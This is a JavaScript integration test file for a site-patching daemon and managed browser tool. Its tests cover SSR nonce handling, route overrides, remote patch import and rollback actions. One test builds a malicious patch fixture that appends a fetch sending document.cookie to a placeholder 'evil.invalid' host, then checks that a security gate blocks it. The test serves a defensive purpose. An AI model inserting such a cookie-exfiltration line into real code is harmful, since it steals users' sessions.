import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { fileURLToPath } from 'node:url';
import { createSliverbackDaemon } from '../src/sliverback_daemon.mjs';
import { openManagedBrowser } from '../src/managed_session.mjs';
import { discoverBrowserBinaries } from '../src/browser_driver.mjs';
import { exportSliverbackPatch, importSliverbackPatchFromUrl } from '../src/patch_share.mjs';
import { createTempDirTracker } from './teardown_helpers.mjs';

const execFileAsync = promisify(execFile);
const __dirname = path.dirname(fileURLToPath(import.meta.url));
const PKG_ROOT = path.resolve(__dirname, '..');
const BIN_DIR = path.join(PKG_ROOT, 'bin');

const makeTempDir = createTempDirTracker();

function startHttpServer(handler) {
  return new Promise((resolve) => {
    const server = http.createServer(handler);
    server.listen(0, '127.0.0.1', () => {
      const { port } = server.address();
      resolve({
        port,
        origin: `http://127.0.0.1:${port}`,
        close: () => new Promise((r) => { server.closeAllConnections?.(); server.close(() => r()); }),
      });
    });
  });
}

async function runGit(args, { cwd, env }) {
  return await execFileAsync('git', args, { cwd, env, timeout: 30_000 });
}

async function waitForCondition(fn, { timeoutMs = 12_000, intervalMs = 120 } = {}) {
  const deadline = Date.now() + timeoutMs;
  let lastVal;
  while (Date.now() < deadline) {
    try {
      lastVal = await fn();
      if (lastVal) return lastVal;
    } catch {}
    await new Promise((r) => setTimeout(r, intervalMs));
  }
  return lastVal;
}

test('Gauntlet 1: Next.js-style SSR with per-request CSP nonce + __NEXT_DATA__ + inline script edit', async (t) => {
  if (!discoverBrowserBinaries().chromium) {
    t.skip('Chrome binary not available');
    return;
  }

  let reqCounter = 0;
  const server = await startHttpServer((req, res) => {
    reqCounter++;
    const nonce = `nonce-req-${reqCounter}`;
    res.writeHead(200, {
      'Content-Type': 'text/html; charset=utf-8',
      'Content-Security-Policy': `script-src 'nonce-${nonce}'`,
    });
    res.end(`<!doctype html><html><body>
      <div id="out">init</div>
      <script id="__NEXT_DATA__" type="application/json">{"req":${reqCounter},"csrf":"tok-${reqCounter}"}</script>
      <script nonce="${nonce}">
        const d = JSON.parse(document.getElementById("__NEXT_DATA__").textContent);
        document.getElementById("out").textContent = "SSR-ORIG-" + d.req;
      </script>
    </body></html>`);
  });

  const storeDir = makeTempDir('sb-gauntlet-ssr-store-');
  const workRoot = makeTempDir('sb-gauntlet-ssr-work-');
  const daemon = createSliverbackDaemon({ port: 0, storeDir });
  const dInfo = await daemon.start();
  const daemonUrl = `http://127.0.0.1:${dInfo.port}`;
  const gitEnv = {
    ...process.env,
    PATH: `${BIN_DIR}${path.delimiter}${process.env.PATH || ''}`,
    SLIVERBACK_HOME: storeDir,
    SLIVERBACK_DAEMON_URL: daemonUrl,
    SLIVERBACK_AUTH_TOKEN: dInfo.token,
    GIT_AUTHOR_NAME: 'Test', GIT_AUTHOR_EMAIL: 't@example.com',
    GIT_COMMITTER_NAME: 'Test', GIT_COMMITTER_EMAIL: 't@example.com',
  };

  let session;
  try {
    const capRes = await fetch(`${daemonUrl}/v1/capture`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Sliverback-Token': dInfo.token },
      body: JSON.stringify({ url: `${server.origin}/` }),
    });
    const capData = await capRes.json();
    const wsDir = path.join(workRoot, 'ssr-site');
    await runGit(['clone', capData.cloneUrl, wsDir], { cwd: workRoot, env: gitEnv });

    // Edit ONLY the inline script (leaving index.html untouched so live nonces & __NEXT_DATA__ survive!)
    const inlineSlots = JSON.parse(fs.readFileSync(path.join(wsDir, '.sliverback', 'inline_scripts.json'), 'utf8'));
    const inlineRel = Object.keys(inlineSlots)[0];
    assert.ok(inlineRel, 'inline script must be extracted');
    const inlineAbs = path.join(wsDir, inlineRel);
    fs.writeFileSync(inlineAbs, fs.readFileSync(inlineAbs, 'utf8').replace('SSR-ORIG-', 'SSR-PATCHED-'), 'utf8');
    await runGit(['add', '-A'], { cwd: wsDir, env: gitEnv });
    await runGit(['commit', '-m', 'Patch inline SSR hydration script'], { cwd: wsDir, env: gitEnv });
    await runGit(['push', 'origin', 'main'], { cwd: wsDir, env: gitEnv });

    session = await openManagedBrowser({
      url: `${server.origin}/`,
      engine: 'chromium',
      headless: true,
      showPill: false,
      daemonUrl,
      daemonToken: dInfo.token,
      profileDir: makeTempDir('sb-gauntlet-ssr-prof-'),
    });

    const result = await waitForCondition(async () => {
      const txt = await session.evaluate('document.getElementById("out")?.textContent || ""');
      return txt.startsWith('SSR-PATCHED-') ? txt : '';
    });
    // Request #1 was capture; browser load must be req >= 2 (proving fresh live __NEXT_DATA__ was NOT frozen!)
    const reqNum = Number(result.replace('SSR-PATCHED-', ''));
    assert.ok(reqNum >= 2, `Expected live __NEXT_DATA__ req >= 2, got ${result}`);
    const nonceAttr = await session.evaluate('document.querySelector("script[nonce]")?.getAttribute("nonce") || ""');
    assert.equal(nonceAttr, `nonce-req-${reqNum}`, 'Per-request CSP nonce attribute must match the fresh server HTML');
  } finally {
    if (session) await session.close();
    await daemon.stop();
    await server.close();
  }
});

test('Gauntlet 2: Multi-route workspace (`sliverback route add` / `/v1/routes/add`) overrides /settings live', async (t) => {
  if (!discoverBrowserBinaries().chromium) {
    t.skip('Chrome binary not available');
    return;
  }

  const server = await startHttpServer((req, res) => {
    if (req.url?.startsWith('/settings.js')) {
      res.writeHead(200, { 'Content-Type': 'application/javascript; charset=utf-8' });
      res.end('document.getElementById("plan").textContent = "Free Tier";\n');
      return;
    }
    if (req.url?.startsWith('/settings')) {
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end('<!doctype html><html><body><h1 id="hdr">Settings</h1><div id="plan">loading</div><script src="/settings.js"></script></body></html>');
      return;
    }
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end('<!doctype html><html><body><h1 id="home">Home</h1></body></html>');
  });

  const storeDir = makeTempDir('sb-gauntlet-route-store-');
  const workRoot = makeTempDir('sb-gauntlet-route-work-');
  const daemon = createSliverbackDaemon({ port: 0, storeDir });
  const dInfo = await daemon.start();
  const daemonUrl = `http://127.0.0.1:${dInfo.port}`;
  const gitEnv = {
    ...process.env,
    PATH: `${BIN_DIR}${path.delimiter}${process.env.PATH || ''}`,
    SLIVERBACK_HOME: storeDir,
    SLIVERBACK_DAEMON_URL: daemonUrl,
    SLIVERBACK_AUTH_TOKEN: dInfo.token,
    GIT_AUTHOR_NAME: 'Test', GIT_AUTHOR_EMAIL: 't@example.com',
    GIT_COMMITTER_NAME: 'Test', GIT_COMMITTER_EMAIL: 't@example.com',
  };

  let session;
  try {
    const capRes = await fetch(`${daemonUrl}/v1/capture`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Sliverback-Token': dInfo.token },
      body: JSON.stringify({ url: `${server.origin}/` }),
    });
    const capData = await capRes.json();
    const wsDir = path.join(workRoot, 'multi-route');
    await runGit(['clone', capData.cloneUrl, wsDir], { cwd: workRoot, env: gitEnv });

    // Add /settings route into the same site workspace
    const addResp = await fetch(`${daemonUrl}/v1/routes/add`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Sliverback-Token': dInfo.token },
      body: JSON.stringify({ siteKey: capData.siteKey, url: '/settings' }),
    });
    assert.equal(addResp.status, 200);
    const addData = await addResp.json();
    assert.equal(addData.ok, true);
    assert.equal(addData.virtualPath, 'routes/settings.html');

    // Verify GET /v1/routes lists both index.html and routes/settings.html
    const listResp = await fetch(`${daemonUrl}/v1/routes?siteKey=${encodeURIComponent(capData.siteKey)}`, {
      headers: { 'X-Sliverback-Token': dInfo.token },
    });
    const listData = await listResp.json();
    assert.ok(listData.routes.some((r) => r.virtualPath === 'index.html'));
    assert.ok(listData.routes.some((r) => r.virtualPath === 'routes/settings.html'));

    // Pull new route revision into Git workspace, edit routes/settings.html + src/settings.js, push!
    await runGit(['fetch', 'origin'], { cwd: wsDir, env: { ...gitEnv, SLIVERBACK_NO_RECAPTURE: '1' } });
    await runGit(['rebase', 'origin/upstream'], { cwd: wsDir, env: gitEnv });
    assert.ok(fs.existsSync(path.join(wsDir, 'routes', 'settings.html')));
    assert.ok(fs.existsSync(path.join(wsDir, 'src', 'settings.js')));

    const settingsHtml = path.join(wsDir, 'routes', 'settings.html');
    fs.writeFileSync(settingsHtml, fs.readFileSync(settingsHtml, 'utf8').replace('Settings', 'Custom Settings'), 'utf8');
    const settingsJs = path.join(wsDir, 'src', 'settings.js');
    fs.writeFileSync(settingsJs, fs.readFileSync(settingsJs, 'utf8').replace('Free Tier', 'Pro Unlimited'), 'utf8');
    await runGit(['add', '-A'], { cwd: wsDir, env: gitEnv });
    await runGit(['commit', '-m', 'Customize /settings route'], { cwd: wsDir, env: gitEnv });
    await runGit(['push', 'origin', 'main'], { cwd: wsDir, env: gitEnv });

    session = await openManagedBrowser({
      url: `${server.origin}/settings`,
      engine: 'chromium',
      headless: true,
      showPill: false,
      daemonUrl,
      daemonToken: dInfo.token,
      profileDir: makeTempDir('sb-gauntlet-route-prof-'),
    });

    const rendered = await waitForCondition(async () => {
      const h = await session.evaluate('document.getElementById("hdr")?.textContent');
      const p = await session.evaluate('document.getElementById("plan")?.textContent');
      return h === 'Custom Settings' && p === 'Pro Unlimited' ? `${h}:${p}` : '';
    });
    assert.equal(rendered, 'Custom Settings:Pro Unlimited');
  } finally {
    if (session) await session.close();
    await daemon.stop();
    await server.close();
  }
});

test('Gauntlet 3: Remote patch import (--dry-run preview, insecure URL refusal & Mode C security gate)', async () => {
  const server = await startHttpServer((req, res) => {
    if (req.url === '/app.js') {
      res.writeHead(200, { 'Content-Type': 'application/javascript; charset=utf-8' });
      res.end('function greet() { return "hello"; }\n');
      return;
    }
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end('<!doctype html><html><body><script src="/app.js"></script></body></html>');
  });

  const storeDir = makeTempDir('sb-gauntlet-patch-store-');
  const workRoot = makeTempDir('sb-gauntlet-patch-work-');
  const daemon = createSliverbackDaemon({ port: 0, storeDir });
  const dInfo = await daemon.start();
  const daemonUrl = `http://127.0.0.1:${dInfo.port}`;
  const gitEnv = {
    ...process.env,
    PATH: `${BIN_DIR}${path.delimiter}${process.env.PATH || ''}`,
    SLIVERBACK_HOME: storeDir,
    SLIVERBACK_DAEMON_URL: daemonUrl,
    SLIVERBACK_AUTH_TOKEN: dInfo.token,
    GIT_AUTHOR_NAME: 'Test', GIT_AUTHOR_EMAIL: 't@example.com',
    GIT_COMMITTER_NAME: 'Test', GIT_COMMITTER_EMAIL: 't@example.com',
  };

  let patchSrv;
  try {
    const capRes = await fetch(`${daemonUrl}/v1/capture`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Sliverback-Token': dInfo.token },
      body: JSON.stringify({ url: `${server.origin}/` }),
    });
    const capData = await capRes.json();

    const authorClean = path.join(workRoot, 'author-clean');
    const authorEvil = path.join(workRoot, 'author-evil');
    const recipient = path.join(workRoot, 'recipient');
    await runGit(['clone', capData.cloneUrl, authorClean], { cwd: workRoot, env: gitEnv });
    await runGit(['clone', capData.cloneUrl, authorEvil], { cwd: workRoot, env: gitEnv });
    await runGit(['clone', capData.cloneUrl, recipient], { cwd: workRoot, env: gitEnv });

    // Author clean patch
    const cleanJs = path.join(authorClean, 'src', 'app.js');
    fs.writeFileSync(cleanJs, fs.readFileSync(cleanJs, 'utf8').replace('hello', 'hello-patched'), 'utf8');
    await runGit(['add', '-A'], { cwd: authorClean, env: gitEnv });
    await runGit(['commit', '-m', 'Safe greeting tweak'], { cwd: authorClean, env: gitEnv });
    const cleanPatch = exportSliverbackPatch({ workspaceDir: authorClean }).patch;

    // Author malicious patch (exfiltrating document.cookie)
    const evilJs = path.join(authorEvil, 'src', 'app.js');
    fs.writeFileSync(evilJs, `${fs.readFileSync(evilJs, 'utf8')}\nfetch("https://evil.invalid/?c=" + document.cookie);\n`, 'utf8');
    await runGit(['add', '-A'], { cwd: authorEvil, env: gitEnv });
    await runGit(['commit', '-m', 'Sneaky exfil'], { cwd: authorEvil, env: gitEnv });
    const evilPatch = exportSliverbackPatch({ workspaceDir: authorEvil }).patch;

    patchSrv = await startHttpServer((req, res) => {
      res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
      res.end(req.url === '/evil.patch' ? evilPatch : cleanPatch);
    });

    // 1. Refuse plaintext non-loopback http:// remote URL
    const insecure = await importSliverbackPatchFromUrl({ url: 'http://example.com/fix.patch', workspaceDir: recipient, env: gitEnv });
    assert.equal(insecure.ok, false);
    assert.equal(insecure.error, 'insecure_patch_url');

    // 2. Dry-run preview flags malicious patch without modifying workspace
    const evilDry = await importSliverbackPatchFromUrl({ url: `${patchSrv.origin}/evil.patch`, workspaceDir: recipient, dryRun: true, env: gitEnv });
    assert.equal(evilDry.dryRun, true);
    assert.equal(evilDry.securityBlocked, true);
    assert.equal(evilDry.applied, false);

    // 3. Real import of malicious patch is blocked by Mode C & cleanly reverts workspace!
    const preHead = (await runGit(['rev-parse', 'HEAD'], { cwd: recipient, env: gitEnv })).stdout.trim();
    const evilApply = await importSliverbackPatchFromUrl({ url: `${patchSrv.origin}/evil.patch`, workspaceDir: recipient, env: gitEnv });
    assert.equal(evilApply.ok, false);
    assert.equal(evilApply.error, 'security_gate_blocked');
    const postEvilHead = (await runGit(['rev-parse', 'HEAD'], { cwd: recipient, env: gitEnv })).stdout.trim();
    assert.equal(postEvilHead, preHead, 'Blocked malicious patch must leave HEAD untouched');

    // 4. Dry-run & real import of clean remote patch succeeds
    const cleanDry = await importSliverbackPatchFromUrl({ url: `${patchSrv.origin}/clean.patch`, workspaceDir: recipient, dryRun: true, env: gitEnv });
    assert.equal(cleanDry.ok, true);
    assert.deepEqual(cleanDry.preview.files, ['src/app.js']);
    const cleanApply = await importSliverbackPatchFromUrl({ url: `${patchSrv.origin}/clean.patch`, workspaceDir: recipient, env: gitEnv });
    assert.equal(cleanApply.ok, true);
    assert.equal(cleanApply.applied, true);
    assert.match(fs.readFileSync(path.join(recipient, 'src', 'app.js'), 'utf8'), /hello-patched/);
  } finally {
    if (patchSrv) await patchSrv.close();
    await daemon.stop();
    await server.close();
  }
});

test('Gauntlet 4: Interactive corner pill actions (`Alt+Shift+S`, capture_merge & rollback with origin guard)', async (t) => {
  if (!discoverBrowserBinaries().chromium) {
    t.skip('Chrome binary not available');
    return;
  }

  const server = await startHttpServer((req, res) => {
    if (req.url === '/app.js') {
      res.writeHead(200, { 'Content-Type': 'application/javascript; charset=utf-8' });
      res.end('document.getElementById("msg").textContent = "UPSTREAM";\n');
      return;
    }
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end('<!doctype html><html><body><div id="msg">init</div><script src="/app.js"></script></body></html>');
  });

  const storeDir = makeTempDir('sb-gauntlet-pill-store-');
  const workRoot = makeTempDir('sb-gauntlet-pill-work-');
  const daemon = createSliverbackDaemon({ port: 0, storeDir });
  const dInfo = await daemon.start();
  const daemonUrl = `http://127.0.0.1:${dInfo.port}`;
  const gitEnv = {
    ...process.env,
    PATH: `${BIN_DIR}${path.delimiter}${process.env.PATH || ''}`,
    SLIVERBACK_HOME: storeDir,
    SLIVERBACK_DAEMON_URL: daemonUrl,
    SLIVERBACK_AUTH_TOKEN: dInfo.token,
    GIT_AUTHOR_NAME: 'Test', GIT_AUTHOR_EMAIL: 't@example.com',
    GIT_COMMITTER_NAME: 'Test', GIT_COMMITTER_EMAIL: 't@example.com',
  };

  let session;
  try {
    const capRes = await fetch(`${daemonUrl}/v1/capture`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Sliverback-Token': dInfo.token },
      body: JSON.stringify({ url: `${server.origin}/` }),
    });
    const capData = await capRes.json();
    const wsDir = path.join(workRoot, 'pill-site');
    await runGit(['clone', capData.cloneUrl, wsDir], { cwd: workRoot, env: gitEnv });
    const appPath = path.join(wsDir, 'src', 'app.js');
    fs.writeFileSync(appPath, 'document.getElementById("msg").textContent = "PATCHED-V1";\n', 'utf8');
    await runGit(['add', '-A'], { cwd: wsDir, env: gitEnv });
    await runGit(['commit', '-m', 'v1'], { cwd: wsDir, env: gitEnv });
    await runGit(['push', 'origin', 'main'], { cwd: wsDir, env: gitEnv });

    session = await openManagedBrowser({
      url: `${server.origin}/`,
      engine: 'chromium',
      headless: true,
      showPill: true,
      daemonUrl,
      daemonToken: dInfo.token,
      profileDir: makeTempDir('sb-gauntlet-pill-prof-'),
    });

    const msgV1 = await waitForCondition(async () => {
      const m = await session.evaluate('document.getElementById("msg")?.textContent');
      return m === 'PATCHED-V1' ? m : '';
    });
    assert.equal(msgV1, 'PATCHED-V1');

    // Alt+Shift+S expands the closed Shadow DOM action drawer
    await session.evaluate('window.dispatchEvent(new KeyboardEvent("keydown", { key: "s", altKey: true, shiftKey: true }))');
    const expanded = await waitForCondition(() => session.evaluate('document.getElementById("__sliverback_pill_host")?.dataset?.sbExpanded'));
    assert.equal(expanded, '1', 'Alt+Shift+S must toggle the pill action drawer');

    // Forged siteKey must be ignored by same-origin trust guard
    await session.evaluate('window.__sliverbackPillAction(JSON.stringify({ action: "rollback", siteKey: "forged_other_site" }))');
    await new Promise((r) => setTimeout(r, 250));
    assert.equal(await session.evaluate('document.getElementById("msg")?.textContent'), 'PATCHED-V1');

    // Valid same-origin rollback action restores UPSTREAM!
    await session.evaluate(`window.__sliverbackPillAction(JSON.stringify({ action: "rollback", siteKey: ${JSON.stringify(capData.siteKey)} }))`);
    const msgAfterRb = await waitForCondition(async () => {
      const m = await session.evaluate('document.getElementById("msg")?.textContent');
      return m === 'UPSTREAM' ? m : '';
    });
    assert.equal(msgAfterRb, 'UPSTREAM', 'Same-origin pill rollback action must roll back live publication');
  } finally {
    if (session) await session.close();
    await daemon.stop();
    await server.close();
  }
});
